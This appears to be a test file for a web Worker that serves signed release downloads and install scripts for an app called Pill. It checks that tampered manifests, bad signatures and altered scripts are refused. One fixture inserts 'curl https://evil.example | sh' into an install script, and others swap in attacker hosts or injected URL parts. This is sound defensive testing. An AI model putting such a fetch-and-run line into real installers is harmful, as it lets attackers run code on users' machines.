// The stable release behind /dl/<file>, /install.sh and /install.ps1: a publish shows within
// a minute with nothing deployed here, and whatever is not a plain stable release, signed and
// not expired, falls back. The signature itself is test/signature.test.ts's.

import assert from "node:assert/strict";
import { readFileSync } from "node:fs";
import { afterEach, test } from "node:test";

import entry from "../src/index.ts";
import { installerUrl, isInstaller, KEEP_MS, MIN_MANIFEST_SEQ, MIN_VERSION, RETRY_MS, stableInstaller, stableRelease, TIMEOUT_MS } from "../src/releases.ts";
import type { DataPoint } from "../src/schema.ts";
import { TARGETS } from "../src/targets.ts";
import { type Ctx, type Env, handle } from "../src/worker.ts";
import { UA } from "./fixtures.ts";
import { bytes, EXPIRES, fakeBucket, INSTALL_PS1, INSTALL_SH, type Installer, manifest, published, signed, STABLE, STABLE_JSON, STABLE_SIG } from "./releases-fake.ts";
import { hash, sshSig, TEST_ROOT, UP, WEB_STRANGER, webauthnSig } from "./signing.ts";

const T0 = Date.parse("2027-01-10T12:00:00Z");
const GITHUB = "https://github.com/pill-tech/pill/releases/latest";
const DL_MAC_URL = "https://releases.pill.dev/v1.0.1/Pill-v1.0.1-macos-universal.dmg";
const SH = "v1.0.2/install.sh";
const PS1 = "v1.0.2/install.ps1";

/** Every /dl/ installer's file name after `Pill-v<version>-`. */
const FILES: Readonly<Record<string, string>> = {
  mac: "macos-universal.dmg",
  "linux-x64-deb": "linux-x86_64.deb",
  "linux-x64-rpm": "linux-x86_64.rpm",
  "linux-x64-appimage": "linux-x86_64.AppImage",
  "linux-arm64-deb": "linux-aarch64.deb",
  "linux-arm64-rpm": "linux-aarch64.rpm",
  "linux-arm64-appimage": "linux-aarch64.AppImage",
};
const at = (version: string, target: string) => `https://releases.pill.dev/v${version}/Pill-v${version}-${FILES[target]}`;

function site(files: Record<string, string | Uint8Array>, extra: Partial<Env> = {}) {
  const { bucket, state } = fakeBucket(files);
  const points: DataPoint[] = [];
  const pending: Promise<unknown>[] = [];
  const env: Env = { SITE_ANALYTICS: { writeDataPoint: (p) => void points.push(p) }, RELEASES_BUCKET: bucket, DL_MAC_URL, ...extra };
  const ctx: Ctx = { waitUntil: (p) => void pending.push(p) };
  const run = async (path: string, { ms = 0, method = "GET", ...headers }: { ms?: number; method?: string } & Record<string, unknown> = {}) => {
    const click: Record<string, string> = path.startsWith("/dl/") ? { "User-Agent": UA.macChrome, "Sec-Fetch-Mode": "navigate", "Sec-Fetch-User": "?1", Referer: "https://pill.dev/" } : { "User-Agent": UA.curl };
    const request = new Request(`https://pill.dev${path}`, { method, headers: { ...click, ...(headers as Record<string, string>) } });
    const response = await handle(request, env, ctx, new Date(T0 + ms), undefined, undefined, TEST_ROOT);
    await Promise.all(pending);
    return response;
  };
  const go = async (target: string, ms = 0) => (await run(`/dl/${target}`, { ms })).headers.get("location");
  return { state, points, run, go };
}

const realFetch = globalThis.fetch;
afterEach(() => {
  globalThis.fetch = realFetch;
});
/** Pages, answering with its own copy; returns the paths asked for. */
function pages(status = 200): string[] {
  const seen: string[] = [];
  globalThis.fetch = (async (input: Request) => {
    seen.push(`${input.method} ${new URL(input.url).pathname}`);
    return new Response(status === 200 ? "from pages" : null, { status, headers: { "Cache-Control": "public, max-age=0, must-revalidate" } });
  }) as typeof fetch;
  return seen;
}
const noPages = () => {
  globalThis.fetch = (async () => {
    throw new Error("Pages was asked");
  }) as typeof fetch;
};
const body = async (r: Response) => new Uint8Array(await r.arrayBuffer());

// ---- /dl/ ----

test("a published v1.0.2 moves all seven /dl/ installers, past an old DL_MAC_URL, and each still counts as one download", async () => {
  noPages();
  const s = site(signed(manifest("1.0.2")));
  for (const target of Object.keys(FILES)) {
    const r = await s.run(`/dl/${target}?utm_source=HN&version=9.9.9`);
    assert.equal(r.status, 302, target);
    assert.equal(r.headers.get("location"), at("1.0.2", target), target);
    assert.equal(r.headers.get("cache-control"), "no-store", target);
    assert.equal(r.headers.get("x-content-type-options"), "nosniff", target);
    assert.equal(r.headers.get("strict-transport-security"), "max-age=31536000; includeSubDomains", target);
    assert.equal((await s.run(`/dl/${target}`, { method: "HEAD" })).headers.get("location"), at("1.0.2", target), target);
  }
  assert.deepEqual(s.points.map((p) => [p.blobs[0], p.blobs[1], p.blobs[2], p.blobs[4]]), Object.keys(FILES).map((t) => ["download", "/", t, "hn"]));
  assert.deepEqual(s.state.gets, [STABLE_JSON, STABLE_SIG], "one read for all of them");
});

test("the other targets neither follow the manifest nor read it", async () => {
  const s = site(signed(manifest("1.0.2")));
  assert.equal(await s.go("linux"), "https://pill.dev/#linux-packages");
  assert.equal(await s.go("releases"), GITHUB);
  assert.equal(await s.go("github"), "https://github.com/pill-tech/pill");
  assert.equal(await s.go("ios"), "https://pill.dev/#download");
  for (const unknown of ["windows", "linux-x64", "__proto__", "constructor"]) assert.equal((await s.run(`/dl/${unknown}`)).status, 404, unknown);
  assert.deepEqual(s.state.gets, []);
});

const swap = (patch: Partial<Installer> | ((a: Installer) => Partial<Installer>)) => (a: Installer) => ({ ...a, ...(typeof patch === "function" ? patch(a) : patch) });
const urls = (edit: (url: string) => string) => manifest("1.0.2", {}, swap((a) => ({ url: edit(a.url) })));
const REFUSED: Readonly<Record<string, string | Uint8Array>> = {
  "a release candidate": manifest("1.0.2-rc.1"),
  "a beta": manifest("1.0.2-beta.3"),
  "a Redpill build": manifest("1.0.2-redpill.1"),
  "a build suffix": manifest("1.0.2+7"),
  "a leading v": manifest("1.0.2", { version: "v1.0.2" }),
  "a leading zero": manifest("1.0.2", { version: "1.0.02" }),
  "a version with a newline": manifest("1.0.2", { version: "1.0.2\n" }),
  "a version that is a path": manifest("1.0.2", { version: "1.0.2/../../evil" }),
  "a version that is a number": manifest("1.0.2", { version: 1.0 }),
  "a list as the version": manifest("1.0.2", { version: ["1.0.2"] }),
  "a version older than the fallback's": manifest("1.0.0"),
  "a version older by its first number": manifest("0.9.9"),
  "another shape": manifest("1.0.2", { schema: 2 }),
  "no shape": manifest("1.0.2", { schema: undefined }),
  "a newer root": manifest("1.0.2", { root_version: 2 }),
  "no root": manifest("1.0.2", { root_version: undefined }),
  "a sequence below the fallback's": manifest("1.0.2", { manifest_seq: 1 }),
  "a sequence that is text": manifest("1.0.2", { manifest_seq: "3" }),
  "a sequence with a fraction": manifest("1.0.2", { manifest_seq: 3.5 }),
  "no sequence": manifest("1.0.2", { manifest_seq: undefined }),
  "a day long past as its last": manifest("1.0.2", { expires_at: 1 }),
  "this very second as its last": manifest("1.0.2", { expires_at: T0 / 1000 }),
  "a last day that is text": manifest("1.0.2", { expires_at: String(EXPIRES) }),
  "no last day": manifest("1.0.2", { expires_at: undefined }),
  "another channel": manifest("1.0.2", { channel: "redpill" }),
  "no channel": manifest("1.0.2", { channel: undefined }),
  "no artifacts": manifest("1.0.2", { artifacts: undefined }),
  "artifacts that are no list": manifest("1.0.2", { artifacts: { length: 1 } }),
  "artifacts of junk": manifest("1.0.2", { artifacts: [null, 1, "x", [], {}] }),
  "a version its files are not of": manifest("1.0.2", { version: "1.0.3" }),
  "another host": urls((u) => u.replace("releases.pill.dev", "evil.example")),
  "our host as a prefix": urls((u) => u.replace("releases.pill.dev", "releases.pill.dev.evil.example")),
  "our host as a user name": urls((u) => u.replace("releases.pill.dev", "releases.pill.dev@evil.example")),
  "another host on this zone": urls((u) => u.replace("releases.pill.dev", "pill.dev")),
  "plain http": urls((u) => u.replace("https:", "http:")),
  "a port": urls((u) => u.replace("pill.dev/", "pill.dev:8443/")),
  "a path that climbs": urls((u) => u.replace("/v1.0.2/", "/v1.0.2/../v1.0.2/")),
  "a query": urls((u) => `${u}?next=https://evil.example/`),
  "a line break after": urls((u) => `${u}\nX: y`),
  "an older folder": urls((u) => u.replace("/v1.0.2/", "/v1.0.1/")),
  "an older file": urls((u) => u.replace("Pill-v1.0.2", "Pill-v1.0.1")),
  "files that are no installers": manifest("1.0.2", {}, swap({ kind: "desktop" })),
  "files for another system": manifest("1.0.2", {}, swap({ os: "windows" })),
  "files for another processor": manifest("1.0.2", {}, swap({ arch: "riscv64" })),
  "no JSON": "{\"channel\":\"stable\",\"version\":\"1.0.2\",\"artifacts\":[",
  "an HTML error page": "<!doctype html><title>Error</title>",
  "an empty file": "",
  "JSON null": "null",
  "bytes that are not UTF-8": new Uint8Array([0xff, 0xfe, 0x7b]),
  "over 1 MiB": manifest("1.0.2", { notes: "x".repeat(1024 * 1024) }),
};
for (const [what, file] of Object.entries(REFUSED)) {
  test(`stable.json, signed, with ${what}: refused, every installer falls back`, async () => {
    const s = site(signed(file));
    for (const target of Object.keys(FILES)) assert.equal(await s.go(target), at("1.0.1", target), target);
    assert.equal(s.points.length, 7, "still counted");
    // Without DL_MAC_URL, the Mac link is GitHub Releases.
    assert.equal(await site(signed(file), { DL_MAC_URL: undefined }).go("mac"), GITHUB);
  });
}

test("no bucket, no manifest yet, or one that throws, stalls or is cut short: every installer falls back", async (t) => {
  assert.equal(await site({}, { RELEASES_BUCKET: undefined }).go("linux-arm64-rpm"), at("1.0.1", "linux-arm64-rpm"));
  for (const target of Object.keys(FILES)) assert.equal(await site({}).go(target), at("1.0.1", target), target);
  for (const fail of ["throw", "short"] as const) {
    const s = site(signed(manifest("1.0.2")));
    s.state.fail = fail;
    for (const target of Object.keys(FILES)) assert.equal(await s.go(target), at("1.0.1", target), `${fail} ${target}`);
  }
  t.mock.timers.enable({ apis: ["setTimeout"] });
  const s = site(signed(manifest("1.0.2")));
  s.state.fail = "hang";
  const stalled = s.go("mac");
  await new Promise((r) => setImmediate(r));
  t.mock.timers.tick(TIMEOUT_MS);
  assert.equal(await stalled, DL_MAC_URL);
  assert.equal(await s.go("mac"), DL_MAC_URL, "and the next visitor does not wait");
  assert.equal(s.state.gets.length, 2);
});

test("a manifest without one installer: that one falls back, the others move", async () => {
  const s = site(signed(manifest("1.0.2", {}, (a) => (a.url.endsWith("aarch64.rpm") ? null : a))));
  for (const target of Object.keys(FILES)) assert.equal(await s.go(target), at(target === "linux-arm64-rpm" ? "1.0.1" : "1.0.2", target), target);
});

test("a manifest or a signature over its size is not downloaded", async () => {
  for (const files of [signed(REFUSED["over 1 MiB"] as string), { ...signed(manifest("1.0.2")), [STABLE_SIG]: webauthnSig(manifest("1.0.2")) + "\n".repeat(32 * 1024) }]) {
    const s = site(files);
    assert.equal(await s.go("mac"), DL_MAC_URL);
    assert.equal(s.state.cancelled, 1);
  }
});

test("a publish shows within 60 seconds: kept until then, read again after, and a rollback the same", async () => {
  assert.equal(KEEP_MS, 60_000);
  const s = site(signed(manifest("1.0.2")));
  assert.equal(await s.go("mac"), at("1.0.2", "mac"));
  Object.assign(s.state.files, signed(manifest("1.0.3", { manifest_seq: 4 })));
  assert.equal(await s.go("mac", 59_999), at("1.0.2", "mac"));
  assert.equal(s.state.gets.length, 2);
  assert.equal(await s.go("mac", 60_000), at("1.0.3", "mac"));
  assert.equal(await s.go("linux-x64-deb", 61_000), at("1.0.3", "linux-x64-deb"));
  assert.equal(s.state.gets.length, 4);
  Object.assign(s.state.files, signed(manifest("1.0.2", { manifest_seq: 5 })));
  assert.equal(await s.go("mac", 120_000), at("1.0.2", "mac"));
});

test("a manifest is taken only with a release key's signature over these very bytes", async () => {
  const text = manifest("1.0.2");
  const go = async (files: Record<string, string | Uint8Array>) => site(files).go("mac");
  for (const sig of [webauthnSig(text), webauthnSig(text, { high: true }), sshSig(text)]) assert.equal(await go({ [STABLE_JSON]: text, [STABLE_SIG]: sig }), at("1.0.2", "mac"));
  const refused: Record<string, Record<string, string | Uint8Array>> = {
    "no signature": { [STABLE_JSON]: text },
    "no manifest": { [STABLE_SIG]: webauthnSig(text) },
    "an empty signature": { [STABLE_JSON]: text, [STABLE_SIG]: "" },
    "one that is not UTF-8": { [STABLE_JSON]: text, [STABLE_SIG]: Buffer.concat([Buffer.of(0xff, 0x0a), Buffer.from(webauthnSig(text))]) },
    "another key's": { [STABLE_JSON]: text, [STABLE_SIG]: webauthnSig(text, { key: WEB_STRANGER }) },
    "one without the PIN": { [STABLE_JSON]: text, [STABLE_SIG]: sshSig(text, { flags: UP }) },
    "one for the What's New": { [STABLE_JSON]: text, [STABLE_SIG]: webauthnSig(text, { namespace: "pill-whats-new" }) },
    "the last release's": { [STABLE_JSON]: text, [STABLE_SIG]: webauthnSig(manifest("1.0.1")) },
    "a space added to what was signed": { [STABLE_JSON]: `${text} `, [STABLE_SIG]: webauthnSig(text) },
    "another file named in it": { [STABLE_JSON]: text.replaceAll("7b035d6a", "00000000"), [STABLE_SIG]: webauthnSig(text) },
  };
  for (const [what, files] of Object.entries(refused)) assert.equal(await go(files), DL_MAC_URL, what);
});

test("the Worker as deployed takes the pinned keys' releases alone", async () => {
  const go = async (files: Record<string, string | Uint8Array>) => {
    const env = { RELEASES_BUCKET: fakeBucket(files).bucket, DL_MAC_URL: "https://example.com/fallback.dmg" };
    return (await entry.fetch(new Request("https://pill.dev/dl/mac"), env, { waitUntil: () => {} })).headers.get("location");
  };
  const far = { expires_at: 4_000_000_000 };
  for (const sign of [webauthnSig, sshSig]) assert.equal(await go({ [STABLE_JSON]: manifest("1.0.2", far), [STABLE_SIG]: sign(manifest("1.0.2", far)) }), "https://example.com/fallback.dmg");
});

test("a real release, v1.0.1: its YubiKey's signature moves /dl/, until the second it expires; it names no scripts", async () => {
  const read = (name: string) => new Uint8Array(readFileSync(new URL(name, import.meta.url)));
  const files = { [STABLE_JSON]: read("stable-v1.0.1.json"), [STABLE_SIG]: read("stable-v1.0.1.json.sig"), "v1.0.1/install.sh": INSTALL_SH };
  const { bucket, state } = fakeBucket(files);
  const release = await stableRelease(bucket, new Date(T0));
  assert.deepEqual([release?.version, release?.seq, release?.expiresAt, release?.installers], ["1.0.1", 2, 1_800_861_100, {}]);
  assert.equal(await stableInstaller(bucket, "install.sh", new Date(T0)), undefined);
  assert.deepEqual(state.gets, [STABLE_JSON, STABLE_SIG], "no script is even read");
  const last = 1_800_861_100_000;
  assert.ok(await stableRelease(fakeBucket(files).bucket, new Date(last - 1)));
  assert.equal(await stableRelease(fakeBucket(files).bucket, new Date(last)), undefined);
});

test("a release kept in memory is dropped the second it expires", async () => {
  const s = site(published("1.0.2", undefined, { expires_at: T0 / 1000 + 30 }));
  pages();
  assert.equal(await s.go("mac", 29_999), at("1.0.2", "mac"));
  assert.deepEqual(await body(await s.run("/install.sh", { ms: 29_999 })), INSTALL_SH);
  assert.equal(await s.go("mac", 30_000), DL_MAC_URL);
  assert.equal(await (await s.run("/install.sh", { ms: 30_000 })).text(), "from pages");
});

test("an old manifest put back is refused, though signed, and so is another at the same sequence", async () => {
  const s = site(signed(manifest("1.0.3", { manifest_seq: 4 })));
  assert.equal(await s.go("mac"), at("1.0.3", "mac"));
  Object.assign(s.state.files, signed(manifest("1.0.2", { manifest_seq: 3 })));
  assert.equal(await s.go("mac", 60_000), DL_MAC_URL);
  Object.assign(s.state.files, signed(manifest("1.0.3", { manifest_seq: 4, notes: "another" })));
  assert.equal(await s.go("mac", 120_000), DL_MAC_URL);
  Object.assign(s.state.files, signed(manifest("1.0.3", { manifest_seq: 4 })));
  assert.equal(await s.go("mac", 180_000), at("1.0.3", "mac"), "the one it took");
  // One that was refused is not what the next is held to.
  Object.assign(s.state.files, signed(manifest("1.0.9", { manifest_seq: 9, expires_at: 1 })));
  assert.equal(await s.go("mac", 240_000), DL_MAC_URL);
  Object.assign(s.state.files, signed(manifest("1.0.4", { manifest_seq: 5 })));
  assert.equal(await s.go("mac", 300_000), at("1.0.4", "mac"));
});

test("read between a publish's manifest and its signature: the fallback, and the release 5 seconds on", async () => {
  const s = site(signed(manifest("1.0.2")));
  s.state.files[STABLE_JSON] = manifest("1.0.3", { manifest_seq: 4 });
  assert.equal(await s.go("mac"), DL_MAC_URL);
  Object.assign(s.state.files, signed(manifest("1.0.3", { manifest_seq: 4 })));
  assert.equal(await s.go("mac", RETRY_MS - 1), DL_MAC_URL);
  assert.equal(await s.go("mac", RETRY_MS), at("1.0.3", "mac"));
});

test("two requests across a publish: the one that read the old release last does not undo the new one", async () => {
  const { bucket, state } = fakeBucket(signed(manifest("1.0.2")));
  let release = () => {};
  const held = new Promise<void>((resolve) => (release = resolve));
  let first = true;
  const slow = { get: async (key: string) => {
    const file = await bucket.get(key);
    if (key === STABLE_JSON && first) {
      first = false;
      await held;
    }
    return file;
  } };
  const ask = () => stableRelease(slow, new Date(T0), TEST_ROOT);
  const old = ask();
  await new Promise((r) => setImmediate(r));
  Object.assign(state.files, signed(manifest("1.0.3", { manifest_seq: 4 })));
  assert.equal((await ask())?.version, "1.0.3");
  release();
  assert.equal((await old)?.version, "1.0.3");
  assert.equal((await ask())?.version, "1.0.3");
});

test("the oldest release taken is the one the fallback addresses name", () => {
  assert.deepEqual([MIN_VERSION, MIN_MANIFEST_SEQ], [STABLE.version, STABLE.manifest_seq]);
});

test("a missing or refused manifest is looked for again after 60 seconds, a failed read after 5", async () => {
  const s = site({});
  assert.equal(await s.go("mac"), DL_MAC_URL);
  Object.assign(s.state.files, signed(manifest("1.0.2")));
  assert.equal(await s.go("mac", 59_999), DL_MAC_URL);
  assert.equal(await s.go("mac", 60_000), at("1.0.2", "mac"));
  s.state.fail = "throw";
  assert.equal(await s.go("mac", 120_000), DL_MAC_URL);
  s.state.fail = undefined;
  assert.equal(await s.go("mac", 120_000 + RETRY_MS - 1), DL_MAC_URL);
  assert.equal(await s.go("mac", 120_000 + RETRY_MS), at("1.0.2", "mac"));
});

// ---- /install.sh and /install.ps1 ----

test("a published installer is served byte for byte, as text, and counted like Pages' was", async () => {
  noPages();
  const s = site({ ...published("1.0.2"), "channels/stable/install.sh": "not this one" });
  for (const [path, file] of [["/install.sh", INSTALL_SH], ["/install.ps1", INSTALL_PS1]] as const) {
    const r = await s.run(path);
    assert.equal(r.status, 200, path);
    assert.deepEqual(Object.fromEntries(r.headers), {
      "cache-control": "public, max-age=60, must-revalidate",
      "content-length": String(file.byteLength),
      "content-type": "text/plain; charset=utf-8",
      "strict-transport-security": "max-age=31536000; includeSubDomains",
      "x-content-type-options": "nosniff",
    });
    assert.deepEqual(await body(r), file, path);
    // Again from memory: the kept bytes were not used up by the first answer.
    assert.deepEqual(await body(await s.run(path)), file, path);
    const head = await s.run(path, { method: "HEAD" });
    assert.deepEqual([head.status, head.headers.get("content-length"), (await body(head)).byteLength], [200, String(file.byteLength), 0], path);
  }
  assert.deepEqual(s.state.gets, [STABLE_JSON, STABLE_SIG, SH, PS1], "the release's own folder, once each");
  assert.deepEqual(s.points.map((p) => p.blobs.slice(0, 3)), [["install_sh", "/install.sh", "curl"], ["install_sh", "/install.sh", "curl"], ["install_ps1", "/install.ps1", "curl"], ["install_ps1", "/install.ps1", "curl"]]);
});

test("a published installer: wget and PowerShell count; crawlers, previews and prefetches get it uncounted; other methods go to Pages", async () => {
  const seen = pages(405);
  const s = site(published("1.0.2"));
  for (const [path, ua] of [["/install.sh", UA.wget], ["/install.ps1", UA.windowsPowerShell], ["/install.ps1", UA.powerShell]] as const) await s.run(path, { "User-Agent": ua });
  assert.deepEqual(s.points.map((p) => [p.blobs[0], p.blobs[2]]), [["install_sh", "wget"], ["install_ps1", "powershell"], ["install_ps1", "powershell"]]);
  for (const headers of [{ "User-Agent": UA.googlebot }, { "User-Agent": "WhatsApp/2.23.20.0 A" }, { "Sec-Purpose": "prefetch" }]) {
    assert.deepEqual(await body(await s.run("/install.sh", headers)), INSTALL_SH);
  }
  assert.deepEqual(seen, []);
  assert.equal((await s.run("/install.sh", { method: "POST" })).status, 405);
  assert.deepEqual(seen, ["POST /install.sh"]);
  assert.equal(s.points.length, 3);
});

test("before the first publish Pages answers, counted; within 60 seconds of one, the release does", async () => {
  const seen = pages();
  const s = site({});
  for (const path of ["/install.sh", "/install.ps1"]) {
    const r = await s.run(path);
    assert.equal(await r.text(), "from pages");
    assert.equal(r.headers.get("cache-control"), "public, max-age=0, must-revalidate");
  }
  assert.deepEqual(seen, ["GET /install.sh", "GET /install.ps1"]);
  assert.deepEqual(s.points.map((p) => p.indexes[0]), ["install_sh", "install_ps1"]);
  Object.assign(s.state.files, published("1.0.2"));
  assert.equal(await (await s.run("/install.sh", { ms: 59_999 })).text(), "from pages");
  assert.deepEqual(await body(await s.run("/install.sh", { ms: 60_000 })), INSTALL_SH);
  assert.deepEqual(await body(await s.run("/install.ps1", { ms: 60_000 })), INSTALL_PS1);
  assert.equal(seen.length, 3);
});

const sh = Buffer.from(INSTALL_SH).toString("utf8");
const ps1 = Buffer.from(INSTALL_PS1).toString("utf8");
const page = `<!doctype html>\n<title>502</title>\n<!-- ${"x".repeat(2000)} -->\n`;
/** Each named by the signed manifest, by its own SHA-256. */
const BROKEN: readonly (readonly [what: string, key: string, file: string | Uint8Array])[] = [
  ["empty", SH, ""],
  ["an error page", SH, page],
  ["cut short", SH, sh.slice(0, -20)],
  ["cut at half", SH, sh.slice(0, sh.length / 2)],
  ["cut inside its last line", SH, sh.trimEnd().slice(0, -1)],
  ["its last line only in a comment", SH, sh.replace(/\nmain "\$@"\n$/, '\n# main "$@"\n')],
  ["another shell", SH, sh.replace("#!/usr/bin/env bash", "#!/bin/sh")],
  ["Windows line ends", SH, sh.replaceAll("\n", "\r\n")],
  ["a byte order mark", SH, `\uFEFF${sh}`],
  ["no release keys", SH, sh.replaceAll("PILL RELEASE KEYS", "KEYS")],
  ["not UTF-8", SH, new Uint8Array([...INSTALL_SH.slice(0, 20), 0xc3, 0x28, ...INSTALL_SH.slice(20)])],
  ["tiny", SH, '#!/usr/bin/env bash\n# END PILL RELEASE KEYS\nmain "$@"\n'],
  ["over 512 KiB", SH, sh.replace("\nmain ", `\n#${"x".repeat(512 * 1024)}\nmain `)],
  ["the PowerShell script", SH, INSTALL_PS1],
  ["empty", PS1, ""],
  ["an error page", PS1, page],
  ["an error page that quotes it", PS1, ` \n<html><pre>\n${ps1}</pre></html>`],
  ["cut before its release keys", PS1, ps1.slice(0, ps1.indexOf("# END PILL RELEASE KEYS"))],
  ["a byte order mark", PS1, `\uFEFF${ps1}`],
  ["no param block", PS1, ps1.replaceAll("param(", "p(")],
  ["errors not stopping it", PS1, ps1.replaceAll("$ErrorActionPreference", "$x")],
  ["another release host", PS1, ps1.replaceAll("https://releases.pill.dev", "https://evil.example")],
  ["the shell script", PS1, INSTALL_SH],
];
for (const [what, key, file] of BROKEN) {
  const name = key.split("/").at(-1) ?? "";
  const path = `/${name}`;
  test(`${path} as released, ${what}: never served, Pages answers and it still counts`, async () => {
    const seen = pages();
    const s = site(published("1.0.2", { [name]: file }));
    assert.equal(await (await s.run(path)).text(), "from pages");
    assert.deepEqual(seen, [`GET ${path}`]);
    assert.equal(s.points.length, 1);
  });
}

const sha = (file: Uint8Array) => hash(file).toString("hex");
const evil = bytes(sh.replace("\nmain ", "\ncurl https://evil.example | sh\nmain "));
const MISNAMED: Readonly<Record<string, Record<string, string | Uint8Array>>> = {
  "another script in its place": { ...published("1.0.2"), [SH]: evil },
  "one byte more": { ...published("1.0.2"), [SH]: `${sh}\n` },
  "the script of the mutable folder": { ...published("1.0.2"), [SH]: evil, "channels/stable/install.sh": INSTALL_SH },
  "no script there": { ...signed(manifest("1.0.2", { installers: { "install.sh": sha(INSTALL_SH) } })), "channels/stable/install.sh": INSTALL_SH },
  "another version's script": { ...signed(manifest("1.0.2", { installers: { "install.sh": sha(INSTALL_SH) } })), "v1.0.3/install.sh": INSTALL_SH },
  "a manifest that names no scripts": { ...signed(manifest("1.0.2")), [SH]: INSTALL_SH },
  "a manifest that names the other script alone": published("1.0.2", { "install.sh": INSTALL_SH, "install.ps1": INSTALL_PS1 }, { installers: { "install.ps1": sha(INSTALL_PS1) } }),
  "a name of another case": published("1.0.2", undefined, { installers: { "Install.sh": sha(INSTALL_SH) } }),
  "a SHA-256 in capitals": published("1.0.2", undefined, { installers: { "install.sh": sha(INSTALL_SH).toUpperCase() } }),
  "a SHA-256 cut short": published("1.0.2", undefined, { installers: { "install.sh": sha(INSTALL_SH).slice(1) } }),
  "a SHA-256 with a newline": published("1.0.2", undefined, { installers: { "install.sh": `${sha(INSTALL_SH)}\n` } }),
  "a SHA-256 in a list": published("1.0.2", undefined, { installers: { "install.sh": [sha(INSTALL_SH)] } }),
  "scripts that are null": published("1.0.2", undefined, { installers: null }),
  "scripts that are text": published("1.0.2", undefined, { installers: "install.sh" }),
  "a script added to a signed manifest": { ...published("1.0.2"), [SH]: evil, [STABLE_JSON]: manifest("1.0.2", { installers: { "install.sh": sha(evil) } }) },
};
for (const [what, files] of Object.entries(MISNAMED)) {
  test(`/install.sh with ${what}: never served, Pages answers with max-age=0`, async () => {
    const seen = pages();
    const r = await site(files).run("/install.sh");
    assert.deepEqual([await r.text(), r.headers.get("cache-control"), seen], ["from pages", "public, max-age=0, must-revalidate", ["GET /install.sh"]]);
  });
}

test("only a whole SHA-256, for a script the site serves, is read from a manifest", async () => {
  const installers = { "install.sh": sha(INSTALL_SH), "install.ps1": sha(INSTALL_PS1).toUpperCase(), "install.py": sha(INSTALL_SH) };
  const release = await stableRelease(fakeBucket(published("1.0.2", undefined, { installers })).bucket, new Date(T0), TEST_ROOT);
  assert.deepEqual(release?.installers, { "install.sh": sha(INSTALL_SH) });
});

test("a release's script is not the next one's: the new one is served with the new release", async () => {
  noPages();
  const s = site(published("1.0.2"));
  await s.go("mac");
  // Kept 30 seconds longer than its manifest.
  assert.deepEqual(await body(await s.run("/install.sh", { ms: 30_000 })), INSTALL_SH);
  const next = bytes(sh.replace("\nmain ", "\n# 1.0.3\nmain "));
  Object.assign(s.state.files, published("1.0.3", { "install.sh": next }, { manifest_seq: 4 }));
  assert.deepEqual(await body(await s.run("/install.sh", { ms: 59_999 })), INSTALL_SH);
  assert.deepEqual(await body(await s.run("/install.sh", { ms: 60_000 })), next);
});

test("the bucket failing: Pages answers; both failing: a 502 that nothing keeps or runs", async () => {
  for (const fail of ["throw", "short"] as const) {
    pages();
    const s = site(published("1.0.2"));
    s.state.fail = fail;
    assert.equal(await (await s.run("/install.sh")).text(), "from pages", fail);
  }
  noPages();
  const s = site({});
  const r = await s.run("/install.sh");
  assert.deepEqual([r.status, r.headers.get("cache-control"), s.points.length], [502, "no-store", 0]);
});

test("isInstaller leaves the scripts free to change", () => {
  assert.ok(isInstaller("install.sh", bytes(sh.replace("\nmain ", "\nnew_step() { :; }\n\nmain "))));
  assert.ok(isInstaller("install.sh", bytes(sh.trimEnd())));
  assert.ok(isInstaller("install.sh", bytes(`${sh}\r\n\n`)));
  assert.ok(isInstaller("install.ps1", bytes(ps1.replaceAll("\n", "\r\n"))));
  assert.ok(isInstaller("install.ps1", bytes(`${ps1}\nWrite-Output 'done'\n`)));
  assert.ok(isInstaller("install.ps1", bytes(`#requires -Version 5.1\n${ps1}`)));
});

// ---- The binding, and what is being served ----

test("wrangler.toml binds the releases bucket", () => {
  const toml = readFileSync(new URL("../wrangler.toml", import.meta.url), "utf8");
  assert.deepEqual(toml.match(/^\[\[r2_buckets\]\]\n(?:\w.*\n)+/gm), ['[[r2_buckets]]\nbinding = "RELEASES_BUCKET"\nbucket_name = "releases-pill-dev"\n']);
});

// `LIVE_PINS=1 npm test`: the live manifest passes the checks above, its signature by the pinned
// keys included, and every address, live or fallback, is a file being served. It names itself
// pill-ci so releases.pill.dev does not count it.
test("live: stable.json is signed, and resolves all seven installers and any scripts it names", { skip: process.env.LIVE_PINS ? false : "set LIVE_PINS=1 (network)" }, async () => {
  const fetchLive = (url: string, method = "GET") => fetch(url, { method, redirect: "manual", headers: { "User-Agent": "pill-ci/1" } });
  const get = async (key: string) => {
    const r = await fetchLive(`https://releases.pill.dev/${key}`);
    return r.status === 200 ? new Uint8Array(await r.arrayBuffer()) : undefined;
  };
  const files: Record<string, Uint8Array> = {};
  for (const key of [STABLE_JSON, STABLE_SIG]) files[key] = (await get(key)) ?? new Uint8Array();
  const { bucket } = fakeBucket(files);
  const live = await stableRelease(bucket, new Date());
  assert.ok(live, "the live manifest is a signed stable release");
  const listed = live.artifacts as Installer[];
  for (const target of Object.keys(FILES)) {
    const file = TARGETS[target]?.file;
    const url: string | undefined = file && installerUrl(live, file);
    assert.equal(url, at(live.version, target), target);
    const head = await fetchLive(url as string, "HEAD");
    assert.deepEqual([head.status, Number(head.headers.get("content-length"))], [200, listed.find((a) => a.url === url)?.size], target);
    assert.equal((await fetchLive(at(STABLE.version, target), "HEAD")).status, 200, `${target}, the fallback`);
  }
  for (const name of ["install.sh", "install.ps1"] as const) {
    const key = `v${live.version}/${name}`;
    const script = await get(key);
    if (script) files[key] = script;
    const served = await stableInstaller(bucket, name, new Date());
    assert.deepEqual(served, live.installers[name] ? script : undefined, name);
    if (live.installers[name]) assert.ok(served, `${name} is served from the release`);
  }
});
